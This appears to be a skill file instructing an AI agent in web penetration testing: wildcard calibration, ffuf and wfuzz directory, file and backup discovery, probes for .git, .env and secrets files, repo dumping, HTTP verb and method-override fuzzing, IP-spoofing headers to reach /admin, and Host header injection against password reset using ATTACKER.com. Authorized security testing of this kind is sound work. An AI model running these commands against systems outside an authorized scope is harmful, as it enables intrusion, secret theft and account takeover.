---
name: param-fuzz/discovery
description: >
  Load this sub-skill for Phases 1-4: Wildcard Calibration, Content Discovery (directories, files, extensions, backups), HTTP Verb Fuzzing, and Header Fuzzing.
---

# Phase 1 — Wildcard Calibration (ALWAYS FIRST)

Before running any wordlist scan, determine whether the server returns a meaningful response for nonexistent paths. A server that returns **200** for everything makes all fuzzing results noise.

**Test:**
```
kali(command="curl -s -o /dev/null -w '%{http_code} %{size_download}' https://TARGET/$(cat /dev/urandom | tr -dc 'a-z0-9' | head -c 16)")
kali(command="curl -s -o /dev/null -w '%{http_code} %{size_download}' https://TARGET/api/$(cat /dev/urandom | tr -dc 'a-z0-9' | head -c 16)")
```

| Response | What to do |
|----------|------------|
| 404 | Safe to fuzz — filter out 404s with `-fc 404` |
| 200 with constant body size | Wildcard 200 — calibrate with `-fs <size>` or `-ac` |
| 200 with variable body size | Must use `-fw` (word count filter) or `-fl` (line count filter) or `-fr` (regex) |
| 302 to login | Filter the redirect: `-fc 302` or `-mc 200,403,500` |

**Always pass `-ac` (auto-calibrate) to ffuf unless you have a specific reason not to.** It performs multiple probe requests internally and sets size/word/line filters automatically.

---

# Phase 2 — Content Discovery: Directories & Files

**Step 2a — Directory enumeration:**

```
kali(command="ffuf -ac -u https://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -mc 200,201,204,301,302,307,401,403,405 -t 40 -o /tmp/dirs.json -of json")
```

After finding directories, recurse into them (thorough depth):
```
kali(command="ffuf -ac -u https://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -recursion -recursion-depth 2 -mc 200,201,204,301,302,307,401,403,405 -t 20 -o /tmp/dirs-recursive.json -of json")
```

**Step 2b — File discovery (with common extensions):**
```
kali(command="ffuf -ac -u https://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt -mc 200,201,204,301,302,307,401,403,405 -t 40")
```

**Step 2c — Extension fuzzing on known paths:**

For every discovered file path (e.g., `/index`), brute-force extensions:
```
kali(command="ffuf -ac -u https://TARGET/indexFUZZ -w /usr/share/seclists/Discovery/Web-Content/web-extensions.txt -mc 200,201,204,301,302,307,401,403 -t 20")
```

Extension wordlist to cover: `.php`, `.php3`, `.php5`, `.phtml`, `.asp`, `.aspx`, `.jsp`, `.jspx`, `.do`, `.action`, `.html`, `.htm`, `.xml`, `.json`, `.yaml`, `.yml`, `.txt`, `.cfg`, `.conf`, `.config`, `.ini`, `.env`, `.log`, `.sql`, `.db`, `.sqlite`, `.bak`, `.backup`, `.old`, `.orig`, `.copy`, `.swp`, `.~`, `.zip`, `.tar.gz`, `.gz`, `.7z`.

**Step 2d — Backup file discovery:**

For every known file (`index.php`, `config.php`, `app.py`, `web.config`, `settings.py`, etc.), probe predictable backup names:
```
kali(command="for f in index.php config.php app.py settings.py web.config application.properties; do
  for ext in .bak .backup .old .orig .copy .swp ~ .zip .tar.gz .1 .0; do
    code=$(curl -s -o /dev/null -w '%{http_code}' https://TARGET/${f}${ext})
    [ \"$code\" != \"404\" ] && echo \"HIT: ${f}${ext} -> $code\"
  done
done")
```

Also check editor swap files for any discovered `.php` or `.py` files:
```
kali(command="ffuf -ac -u https://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/Common-DB-Backups.txt -mc 200,206 -t 20")
```

**Step 2e — Sensitive file hunting:**
```
kali(command="ffuf -ac -u https://TARGET/FUZZ -w /usr/share/seclists/Discovery/Web-Content/CommonBackdoors-PHP.fuzz.txt -mc 200 -t 20")
```

Always probe these regardless:
```
http(action="request", url="https://TARGET/.git/HEAD")
http(action="request", url="https://TARGET/.git/config")
http(action="request", url="https://TARGET/.env")
http(action="request", url="https://TARGET/.DS_Store")
http(action="request", url="https://TARGET/wp-config.php.bak")
http(action="request", url="https://TARGET/config.php.bak")
http(action="request", url="https://TARGET/database.yml")
http(action="request", url="https://TARGET/secrets.yml")
http(action="request", url="https://TARGET/phpinfo.php")
http(action="request", url="https://TARGET/server-status")
http(action="request", url="https://TARGET/server-info")
http(action="request", url="https://TARGET/crossdomain.xml")
http(action="request", url="https://TARGET/clientaccesspolicy.xml")
```

**Finding criteria:**
- `.git/HEAD` returns `ref: refs/heads/` → **Critical** — dump the whole repo with `kali(command="git-dumper https://TARGET/.git /tmp/repo")`
- `.env` or `config.php.bak` with credentials → **Critical**
- `phpinfo.php` accessible → **Medium**
- Any `.bak`/`.old` file with source code → **High**
- `.DS_Store` present → **Low** (lists directory contents)

---

# Phase 3 — HTTP Verb Fuzzing

For every endpoint in the coverage matrix, test every HTTP method. Many apps only implement GET/POST but don't explicitly reject PUT/DELETE/TRACE, leading to logic bypasses or unintended state changes.

```
kali(command="wfuzz -c -z list,GET-POST-PUT-DELETE-PATCH-HEAD-OPTIONS-TRACE-CONNECT-PROPFIND-PROPPATCH-MKCOL-COPY-MOVE-LOCK-UNLOCK -X FUZZ https://TARGET/api/user/1 2>/dev/null | grep -v '404'")
```

Or with ffuf:
```
kali(command="ffuf -u https://TARGET/api/user/1 -X FUZZ -w /usr/share/seclists/Fuzzing/http-request-methods.txt -mc 200,201,204,302,400,405,500 -t 10")
```

**What to look for per method:**

| Method | Finding if accepted |
|--------|-------------------|
| `PUT` on a resource URL | May allow arbitrary file write or resource replacement |
| `DELETE` on a resource | May allow unauthorized deletion |
| `TRACE` | Reflects request headers → Cross-Site Tracing (XST), useful for bypassing HttpOnly |
| `OPTIONS` | Check `Allow:` header — lists every method the server supports, including undocumented ones |
| `CONNECT` | Proxy abuse if accepted |
| `HEAD` | If different response than GET (different auth behavior, different headers) |
| Any method returning `405` on path A but `200` on path A/ (trailing slash) | WAF/router inconsistency |

Also test **method override headers** on POST endpoints:
```
http(action="request", url="https://TARGET/api/user/1", method="POST",
  headers={"X-HTTP-Method-Override": "DELETE", "X-Method-Override": "DELETE", "_method": "DELETE"})
```

---

# Phase 4 — Header Fuzzing

HTTP headers are frequently gated by trust assumptions. Applications often expose different functionality or bypass access controls based on header values.

**Step 4a — IP source spoofing / internal bypass:**
```
# Try to bypass IP-based access controls:
http(action="request", url="https://TARGET/admin",
  headers={
    "X-Forwarded-For": "127.0.0.1",
    "X-Real-IP": "127.0.0.1",
    "X-Originating-IP": "127.0.0.1",
    "X-Remote-IP": "127.0.0.1",
    "X-Client-IP": "127.0.0.1",
    "True-Client-IP": "127.0.0.1",
    "CF-Connecting-IP": "127.0.0.1"
  }
)
```
Send each header individually — some apps only trust one specific header.

**Step 4b — Custom header discovery:**
```
kali(command="ffuf -u https://TARGET/ -H 'FUZZ: test' -w /usr/share/seclists/Discovery/Web-Content/x-custom-headers.txt -mc 200,302,403,500 -fw <baseline_word_count> -t 20")
```

Common high-value headers to probe manually:
```
X-Internal: true
X-Admin: true
X-Debug: 1
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Override-URL: /admin
X-Forwarded-Host: internal.target.com
X-Forwarded-Proto: https
X-Api-Version: 2
X-Feature-Flag: admin
X-Tenant-ID: 1
X-User-ID: 1
X-Role: admin
X-Auth-Override: admin
```

**Step 4c — User-Agent gating:**
```
kali(command="ffuf -u https://TARGET/ -H 'User-Agent: FUZZ' -w /usr/share/seclists/Fuzzing/User-Agents/user-agents.txt -mc 200,302,403 -fw <baseline> -t 10")
```
Some admin panels or mobile-only features only render for specific User-Agent strings.

**Step 4d — Host header injection (for password reset / OAuth):**
```
http(action="request", url="https://TARGET/password-reset", method="POST",
  headers={"Host": "ATTACKER.com"},
  body="email=victim@example.com"
)
```
If the password reset email contains `ATTACKER.com` in the link → Host header injection confirmed.
